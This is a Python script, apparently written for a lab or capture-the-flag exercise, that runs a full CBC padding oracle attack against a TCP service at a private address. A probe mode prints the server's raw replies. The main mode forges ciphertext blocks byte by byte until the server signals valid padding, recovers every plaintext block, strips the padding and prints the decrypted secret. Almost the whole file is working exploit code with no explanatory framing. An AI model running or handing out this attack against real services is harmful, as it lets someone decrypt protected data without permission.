#!/usr/bin/env python3
"""
attack_probe_and_attack.py

Modes:
 - --probe : send a few trial ciphertexts and print the raw server replies for inspection.
 - default : attempt the full multi-block padding oracle attack, using a validator token.

Usage:
  python3 attack_probe_and_attack.py --host 10.9.0.80 --port 6000 --probe
  python3 attack_probe_and_attack.py --host 10.9.0.80 --port 6000 --validator "Valid"

Notes:
 - The probe prints raw responses for the first block's K=1 byte trials (i=0..15 by default).
 - After probe you should set --validator to the exact token you found (case-sensitive) for most reliable runs.
"""
import socket, argparse, sys, time
from binascii import hexlify, unhexlify

BLOCK = 16

def xor_bytes(a: bytes, b: bytes) -> bytes:
    return bytes(x ^ y for x, y in zip(a, b))

class PaddingOracle:
    def __init__(self, host, port, timeout=5.0):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.settimeout(timeout)
        self.sock.connect((host, port))
        data = self.sock.recv(8192)
        if not data:
            raise RuntimeError("No data from server on connect")
        self.ciphertext_hex = data.decode(errors='ignore').strip()
        self.ctext = unhexlify(self.ciphertext_hex)

    def send_and_recv(self, ctext_bytes: bytes) -> str:
        """Send hex-encoded ciphertext line and return raw reply string (no processing)."""
        self.sock.send(hexlify(ctext_bytes) + b'\n')
        try:
            resp = self.sock.recv(8192)
            return resp.decode(errors='ignore').strip()
        except socket.timeout:
            return "<TIMEOUT>"

    def close(self):
        try:
            self.sock.close()
        except:
            pass

def default_validator(resp: str, validator_token: str = None) -> bool:
    """Return True if resp indicates valid padding according to chosen validator.
       If validator_token provided, match it exactly (case-sensitive substring).
       Otherwise, try strict standard 'Valid' then tolerant checks.
    """
    if resp is None:
        return False
    if validator_token:
        return validator_token in resp
    # try strict first
    if "Valid" in resp:
        return True
    # tolerant fallback
    st = resp.strip().lower()
    if "valid" in st:
        return True
    if ("ok" in st and "not" not in st) or ("1" == st):
        return True
    return False

def probe_server(oracle: PaddingOracle, num_trials=16):
    """Probe server replies for the first block's last-byte trials (i=0..num_trials-1).
       Prints raw replies so we can inspect exact strings.
    """
    data = oracle.ctext
    blocks = [data[i:i+BLOCK] for i in range(0, len(data), BLOCK)]
    IV = blocks[0]
    C1 = blocks[1]
    C2 = blocks[2] if len(blocks) > 2 else bytearray(BLOCK)
    print("Ciphertext (hex):", oracle.ciphertext_hex)
    print("IV:", IV.hex())
    print("C1:", C1.hex())
    if len(blocks) > 2:
        print("C2:", C2.hex())
    else:
        print("Only two blocks (IV+C1). Probing with IV+C1 as the target.")

    print("\nPROBE: sending trials for K=1 (last byte) i=0..{} and printing raw replies".format(num_trials-1))
    cc1 = bytearray(BLOCK)
    for i in range(num_trials):
        cc1[BLOCK-1] = i
        trial = IV + bytes(cc1) + (C2 if len(blocks)>2 else C1)
        resp = oracle.send_and_recv(trial)
        print(f"i=0x{i:02x} -> RAW_REPLY: {repr(resp)}")
    print("\nProbe complete. Inspect raw replies above to choose a validator token (e.g. 'Valid').")

def recover_block(oracle: PaddingOracle, IV: bytes, C_prev: bytes, C_curr: bytes, validator_token=None, verbose=False):
    """Simple deterministic attack using validator_token (str). Does NOT backtrack.
       Use a strict validator token (e.g. 'Valid') for best results.
    """
    D = bytearray(BLOCK)
    CC1 = bytearray(BLOCK)
    for K in range(1, BLOCK+1):
        found = False
        # set previously discovered bytes so they decrypt to K
        for j in range(1, K):
            idx = BLOCK - j
            CC1[idx] = D[idx] ^ K
        for i in range(256):
            CC1[BLOCK-K] = i
            trial = IV + bytes(CC1) + C_curr
            resp = oracle.send_and_recv(trial)
            if default_validator(resp, validator_token):
                D[BLOCK-K] = i ^ K
                if verbose:
                    print(f"[+] K={K:02d} i=0x{i:02x} -> D[{BLOCK-K}] = 0x{D[BLOCK-K]:02x}")
                found = True
                break
        if not found:
            raise RuntimeError(f"No valid i found for K={K} (try running --probe to inspect raw replies)")
    P = xor_bytes(bytes(D), C_prev)
    return P

def decrypt_all_blocks(oracle: PaddingOracle, validator_token=None, verbose=False):
    data = oracle.ctext
    blocks = [data[i:i+BLOCK] for i in range(0, len(data), BLOCK)]
    IV = blocks[0]
    plaintext = bytearray()
    for bidx in range(1, len(blocks)):
        C_prev = blocks[bidx-1]
        C_curr = blocks[bidx]
        if verbose:
            print(f"\nDecrypting block {bidx} (C_prev idx {bidx-1})")
        P = recover_block(oracle, IV, C_prev, C_curr, validator_token=validator_token, verbose=verbose)
        plaintext += P
        if verbose:
            print(f"Recovered block {bidx} hex: {P.hex()}")
    return bytes(plaintext)

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="10.9.0.80")
    ap.add_argument("--port", type=int, default=6000)
    ap.add_argument("--probe", action="store_true", help="Probe server and print raw replies for small sample")
    ap.add_argument("--validator", default=None, help="Exact substring expected in valid-padding reply (case-sensitive).")
    ap.add_argument("--trials", type=int, default=16, help="Number of probe trials to print (first N i values).")
    ap.add_argument("--verbose", action="store_true")
    args = ap.parse_args()

    print(f"Connecting to {args.host}:{args.port} ...")
    oracle = PaddingOracle(args.host, args.port)
    print("Received ciphertext (hex):", oracle.ciphertext_hex)

    try:
        if args.probe:
            probe_server(oracle, num_trials=args.trials)
            return

        # If no validator specified, we'll first try strict 'Valid', else fall back.
        validator = args.validator
        if validator is None:
            print("No --validator specified. Script will first try strict 'Valid' token then tolerant fallback.")
            validator = "Valid"

        recovered = decrypt_all_blocks(oracle, validator_token=validator, verbose=args.verbose)
        # attempt PKCS#5/#7 strip
        pad = recovered[-1]
        if 1 <= pad <= BLOCK and recovered.endswith(bytes([pad])*pad):
            stripped = recovered[:-pad]
            print(f"\nDetected and removed padding length {pad}")
        else:
            stripped = recovered
            print("\nNo standard padding detected (or wrong validator).")

        print("\nFINAL plaintext (hex):")
        print(recovered.hex())
        print("\nFINAL plaintext (ascii, '.' for non-printables):")
        print(''.join(chr(b) if 32 <= b <= 126 else '.' for b in stripped))

    finally:
        oracle.close()

if __name__ == "__main__":
    main()
